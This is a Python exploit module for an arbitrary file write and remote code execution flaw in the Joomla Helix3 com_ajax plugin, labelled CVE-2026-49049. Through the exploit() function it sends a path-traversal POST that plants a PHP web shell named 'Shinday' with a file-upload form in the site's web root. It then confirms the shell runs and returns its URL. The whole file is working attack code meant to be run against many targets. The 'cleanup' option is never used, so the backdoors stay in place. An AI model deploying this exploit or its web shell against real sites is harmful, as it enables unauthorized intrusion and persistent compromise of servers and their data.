# function/cve_2026_49049.py
"""
CVE-2026-49049 — Joomla Helix3 com_ajax Arbitrary File Write / RCE

Attack:
    POST /index.php?option=com_ajax&plugin=helix3&format=json
         data[action]=save
         data[layoutName]=../../../tmp_<rand>.php
         data[content]=<php payload>
    -> file written at web root as tmp_<rand>.php
    -> access via /tmp_<rand>.php.json (com_ajax's .json suffix)

Outcomes:
    vuln  : PHP executed  -> real RCE           -> details['shell_url'] set
    raw   : PHP not exec  -> write only         -> details['raw_write_url'] set
    none  : write failed

Contract: exploit(target, **kwargs) -> dict
"""

import re
import time
import random
import string
from typing import Optional

try:
    import requests
    _HAS_REQUESTS = True
except ImportError:
    _HAS_REQUESTS = False

try:
    import urllib3
    urllib3.disable_warnings()
except Exception:
    pass


VULN_ID         = "CVE-2026-49049"
VULN_NAME       = "Joomla Helix3 com_ajax Arbitrary File Write / RCE"
DEFAULT_TIMEOUT = 5

ENDPOINT_TPL = "/index.php?option=com_ajax&plugin=helix3&format=json"
TRAVERSAL_PATHS = ("../../../", "../../../../")
SHELL_MARKER = "Shinday"

UA = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
    "AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
)

SHELL_CONTENT = (
    '<?php $s = "Shinday"; '
    'echo \'<center><pre><br><br><h1 style="color:red;">\'.$s.\'</h1><br>\'.php_uname()."\\n"; '
    'echo \'<form method="post" enctype="multipart/form-data">\'; '
    'echo \'<input type="file" name="file">\'; '
    'echo \'<input name="upload" type="submit" value="Upload">\'; '
    'echo \'</form>\'; '
    'if(isset($_POST[\'upload\'])){'
    '$tmp=$_FILES[\'file\'][\'tmp_name\'];$name=$_FILES[\'file\'][\'name\'];'
    'if(@move_uploaded_file($tmp,$name)){echo \'<b style="color:green;">Upload success</b>\';'
    'echo \'<a href="\'.$name.\'" target="_blank">Click here</a>\';}'
    'else{echo \'<b style="color:red;">Upload failed</b>\';}}'
    '?>'
)


def _mk_session(timeout):
    if not _HAS_REQUESTS:
        raise RuntimeError("requests library not installed")
    s = requests.Session()
    s.headers.update({
        "User-Agent": UA,
        "Content-Type": "application/x-www-form-urlencoded",
    })
    s.verify = False
    s.request_timeout = timeout
    return s


def _normalize_base(raw):
    raw = (raw or "").strip().rstrip("/")
    if not raw:
        return None
    if not raw.startswith(("http://", "https://")):
        raw = "http://" + raw
    return raw


def _rand_name():
    suffix = "".join(random.choice(string.digits) for _ in range(6))
    return "tmp_%d_%s.php" % (int(time.time()), suffix)


def _try_path(s, base, layout_path, content, timeout):
    endpoint = base + ENDPOINT_TPL
    payload = {
        "data[action]": "save",
        "data[layoutName]": layout_path,
        "data[content]": content,
    }
    result = {"layout": layout_path, "post_status": None, "get_status": None,
              "classified": None, "error": None, "test_url": None}
    try:
        r = s.post(endpoint, data=payload, timeout=timeout, allow_redirects=False)
    except requests.RequestException as e:
        result["error"] = "post: %s" % e
        return result
    result["post_status"] = r.status_code
    if r.status_code != 200:
        result["error"] = "post http %d" % r.status_code
        return result

    filename = layout_path.rsplit("/", 1)[-1]
    test_url = "%s/%s.json" % (base, filename)
    result["test_url"] = test_url
    try:
        cek = s.get(test_url, timeout=timeout)
    except requests.RequestException as e:
        result["error"] = "get: %s" % e
        return result
    result["get_status"] = cek.status_code
    if cek.status_code != 200:
        result["error"] = "get http %d" % cek.status_code
        return result

    text = cek.text or ""
    has_marker = SHELL_MARKER in text
    has_php_tag = "<?php" in text
    if has_marker and not has_php_tag:
        result["classified"] = "vuln"
    elif has_marker and has_php_tag:
        result["classified"] = "raw"
    else:
        result["classified"] = "no_marker"
    return result


def exploit(target, debug=False, cleanup=True, timeout=DEFAULT_TIMEOUT,
            shell_content=None, **kwargs):
    if not _HAS_REQUESTS:
        return {
            "success": False, "rce": False,
            "target": target, "vuln": VULN_ID,
            "output": "", "details": {"shell_url": None, "uploaded": False},
            "error": "requests library not installed (pip install requests)",
        }

    base = _normalize_base(target)
    if not base:
        return {
            "success": False, "rce": False,
            "target": target, "vuln": VULN_ID,
            "output": "", "details": {"shell_url": None, "uploaded": False},
            "error": "invalid target url",
        }

    content = shell_content if shell_content is not None else SHELL_CONTENT
    filename = _rand_name()

    details = {"target": base, "attempts": [], "filename": filename,
               "shell_url": None, "raw_write_url": None, "uploaded": False}
    error = None
    rce = False
    uploaded = False
    shell_url = None
    raw_url = None
    status = None

    try:
        s = _mk_session(timeout)
    except Exception as e:
        details["shell_url"] = None
        return {
            "success": False, "rce": False,
            "target": base, "vuln": VULN_ID,
            "output": "", "details": details,
            "error": "session init failed: %s" % e,
        }

    try:
        for prefix in TRAVERSAL_PATHS:
            layout_path = prefix + filename
            attempt = _try_path(s, base, layout_path, content, timeout)
            details["attempts"].append(attempt)
            if debug:
                print("  [%s] post=%s get=%s class=%s err=%s" % (
                    layout_path, attempt.get("post_status"),
                    attempt.get("get_status"), attempt.get("classified"),
                    attempt.get("error"),
                ))
            c = attempt.get("classified")
            if c == "vuln":
                rce = True
                uploaded = True
                shell_url = attempt.get("test_url")
                status = "rce"
                break
            elif c == "raw":
                # not a usable webshell -> record separately, keep going
                uploaded = True
                if raw_url is None:
                    raw_url = attempt.get("test_url")
                status = "arbitrary_write"
                continue
    except Exception as e:
        error = "unexpected: %s" % e
    finally:
        try:
            s.close()
        except Exception:
            pass

    if rce:
        summary = "RCE confirmed: PHP executed at %s" % shell_url
    elif uploaded:
        summary = "arbitrary file write at %s (PHP not executed — not a usable shell)" % raw_url
        error = "php not executed (raw write only)"
    else:
        summary = "not vulnerable / write failed"
        if not error:
            last = details["attempts"][-1] if details["attempts"] else {}
            error = last.get("error") or "no marker in response"

    return {
        "success": bool(rce or uploaded),
        "rce": bool(rce),
        "target": base,
        "vuln": VULN_ID,
        "output": summary,
        "details": {
            "filename": filename,
            "status": status,
            "shell_url": shell_url,           # only if rce
            "raw_write_url": raw_url,         # write only, NOT executable
            "uploaded": uploaded,
            "attempts": details["attempts"],
        },
        "error": None if rce else error,
    }